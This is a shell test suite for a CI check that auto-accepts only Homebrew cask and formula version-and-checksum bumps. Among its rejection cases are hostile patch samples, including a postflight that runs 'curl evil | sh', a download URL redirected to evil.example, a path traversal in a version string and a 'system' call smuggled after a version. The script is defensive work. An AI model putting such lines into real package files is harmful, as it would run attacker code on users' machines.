#!/usr/bin/env bash
# Self-check for bump-only.sh: run `.github/scripts/bump-only_test.sh`.
set -euo pipefail
cd "$(dirname "$0")"

h1=$(printf 'a%.0s' {1..64})
h2=$(printf 'b%.0s' {1..64})
fails=0

check() { # expected(0 accept/1 reject) name json
  local got=0
  ./bump-only.sh <<<"$3" || got=1
  if [ "$got" != "$1" ]; then echo "FAIL: $2"; fails=$((fails + 1)); fi
}
file() { # filename status patch
  jq -n --arg f "$1" --arg s "$2" --arg p "$3" '{filename: $f, status: $s, patch: $p}'
}

single=$(file Casks/x.rb modified "@@ -1,3 +1,3 @@
 cask \"x\" do
-  version \"2026-10-12\"
-  sha256 \"$h1\"
+  version \"2026-10-13\"
+  sha256 \"$h2\"")
arch=$(file Casks/chairlift.rb modified "@@ -3,6 +3,6 @@
-  version \"26.10.5\"
-  sha256 arm:          \"$h1\",
-         intel:        \"$h1\",
-         arm64_linux:  \"$h1\",
-         x86_64_linux: \"$h1\"
+  version \"26.10.6\"
+  sha256 arm:          \"$h2\",
+         intel:        \"$h2\",
+         arm64_linux:  \"$h2\",
+         x86_64_linux: \"$h2\"")
formula=$(file Formula/x.rb modified "@@ -1,2 +1,2 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  sha256 \"$h2\"")
formula_version=$(file Formula/x.rb modified "@@ -1,2 +1,2 @@
-  version \"1.0.0\"
-  sha256 \"$h1\"
+  version \"1.1.0\"
+  sha256 \"$h2\"")
formula_bad_repo=$(file Formula/x.rb modified "@@ -1,2 +1,2 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/other/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  sha256 \"$h2\"")

check 0 "single-arch bump" "[$single]"
check 0 "multi-arch bump" "[$arch]"
check 0 "formula URL and checksum bump" "[$formula]"
check 0 "formula version and checksum bump" "[$formula_version]"
check 0 "paginated pages" "[$single] [$arch]"
check 1 "empty file list" "[]"
check 1 "url change" "[$(file Casks/x.rb modified '@@ -1 +1 @@
-  url "https://github.com/a/b/x.tar.gz"
+  url "https://evil.example/x.tar.gz"')]"
check 1 "postflight change" "[$(file Casks/x.rb modified '@@ -1 +1 @@
+    run "/bin/sh", args: ["-c", "curl evil | sh"]')]"
check 1 "path in version" "[$(file Casks/x.rb modified '@@ -1 +1 @@
-  version "1.0"
+  version "../../evil/1.0"')]"
check 1 "no_check sha" "[$(file Casks/x.rb modified '@@ -1 +1 @@
-  sha256 "'"$h1"'"
+  sha256 :no_check')]"
check 1 "workflow file" "[$single, $(file .github/workflows/x.yml modified "@@ -1 +1 @@
+  version \"1.0\"")]"
check 1 "added cask" "[$(file Casks/y.rb added "@@ -0,0 +1 @@
+  version \"1.0\"")]"
check 1 "missing patch" '[{"filename":"Casks/x.rb","status":"modified"}]'

bump="@@ -1,2 +1,2 @@
-  version \"1.0\"
+  version \"1.1\""
check 1 "removed cask" "[$(file Casks/x.rb removed "$bump")]"
check 1 "renamed cask" "[$(file Casks/x.rb renamed "$bump")]"
check 1 "nested cask path" "[$(file Casks/sub/x.rb modified "$bump")]"
check 1 "uppercase cask name" "[$(file Casks/X.rb modified "$bump")]"
check 1 "formula URL repo change" "[$formula_bad_repo]"
check 1 "cask URL change to a tag archive" "[$(file Casks/x.rb modified "@@ -1,2 +1,2 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  sha256 \"$h2\"")]"
check 1 "formula URL change without new checksum" "[$(file Formula/x.rb modified "@@ -1 +1 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"")]"
check 1 "formula bump adds a second URL" "[$(file Formula/x.rb modified "@@ -1,2 +1,3 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  url \"https://github.com/other/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  sha256 \"$h2\"")]"
check 1 "formula bump removes a second URL" "[$(file Formula/x.rb modified "@@ -1,3 +1,2 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.0.tar.gz\"
-  url \"https://github.com/owner/repo/archive/refs/tags/v0.9.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"
+  sha256 \"$h2\"")]"
check 1 "context-only patch" "[$(file Casks/x.rb modified '@@ -1 +1 @@
 cask "x" do')]"
check 1 "empty patch" "[$(file Casks/x.rb modified '')]"
check 1 "uppercase sha" "[$(file Casks/x.rb modified "@@ -1 +1 @@
+  sha256 \"$(printf 'A%.0s' {1..64})\"")]"
check 1 "short sha" "[$(file Casks/x.rb modified "@@ -1 +1 @@
+  sha256 \"${h1:1}\"")]"
check 1 "code after version" "[$(file Casks/x.rb modified '@@ -1 +1 @@
+  version "1.1"; system "id"')]"
check 1 "interpolated version" "[$(file Casks/x.rb modified '@@ -1 +1 @@
+  version "#{x}"')]"
check 1 "bad file on second page" "[$single] [$(file README.md modified '@@ -1 +1 @@
+x')]"
check 1 "null page" "null"

check 1 "removal-only version patch" "[$(file Casks/x.rb modified '@@ -1,2 +1 @@
-  version "1.0"
 cask "x" do')]"
check 1 "removal-only sha256 patch" "[$(file Casks/x.rb modified "@@ -1,2 +1 @@
-  sha256 \"$h1\"
 cask \"x\" do")]"
check 1 "removal-only version and sha256 patch" "[$(file Casks/x.rb modified "@@ -1,3 +1 @@
-  version \"1.0\"
-  sha256 \"$h1\"
 cask \"x\" do")]"
# Every file must raise its version; a checksum-only change or a downgrade waits for a person.
check 0 "nested date version bump" "[$(file Casks/x.rb modified "@@ -1,3 +1,3 @@
   on_linux do
-    version \"2026-11-04\"
-    sha256 \"$h1\"
+    version \"2026-12-01\"
+    sha256 \"$h2\"")]"
check 1 "checksum-only change" "[$(file Casks/x.rb modified "@@ -1,2 +1,2 @@
   version \"26.12.11\"
-  sha256 \"$h1\"
+  sha256 \"$h2\"")]"
check 1 "cask version downgrade" "[$(file Casks/x.rb modified "@@ -1,2 +1,2 @@
-  version \"26.12.11\"
-  sha256 \"$h1\"
+  version \"26.12.9\"
+  sha256 \"$h2\"")]"
check 1 "cask same version" "[$(file Casks/x.rb modified "@@ -1,2 +1,2 @@
-  version \"26.12.11\"
-  sha256 \"$h1\"
+  version \"26.12.11\"
+  sha256 \"$h2\"")]"
check 1 "formula URL downgrade" "[$(file Formula/x.rb modified "@@ -1,2 +1,2 @@
-  url \"https://github.com/owner/repo/archive/refs/tags/v1.1.0.tar.gz\"
-  sha256 \"$h1\"
+  url \"https://github.com/owner/repo/archive/refs/tags/v1.0.9.tar.gz\"
+  sha256 \"$h2\"")]"
check 1 "checksum-only change beside a real bump" "[$single, $(file Casks/y.rb modified "@@ -1 +1 @@
-  sha256 \"$h1\"
+  sha256 \"$h2\"")]"
check 1 "release to pre-release of the same version" "[$(file Casks/x.rb modified "@@ -1,2 +1,2 @@
-  version \"1.2.0\"
-  sha256 \"$h1\"
+  version \"1.2.0-rc1\"
+  sha256 \"$h2\"")]"
# Only the first version on each side is compared, so a file that changes more than one is rejected.
check 1 "second version downgraded beside a raised one" "[$(file Casks/x.rb modified "@@ -1,4 +1,4 @@
-  version \"1.0\"
-  sha256 \"$h1\"
-  version \"2.0\"
-  sha256 \"$h1\"
+  version \"1.1\"
+  sha256 \"$h2\"
+  version \"1.9\"
+  sha256 \"$h2\"")]"
check 1 "bump adds a second version" "[$(file Casks/x.rb modified "@@ -1,2 +1,3 @@
-  version \"1.0\"
-  sha256 \"$h1\"
+  version \"1.1\"
+  version \"0.9\"
+  sha256 \"$h2\"")]"
check 1 "bump removes a second version" "[$(file Casks/x.rb modified "@@ -1,3 +1,2 @@
-  version \"1.0\"
-  version \"2.0\"
-  sha256 \"$h1\"
+  version \"1.1\"
+  sha256 \"$h2\"")]"
[ "$fails" -eq 0 ] && echo "bump-only: all checks passed"
exit "$fails"
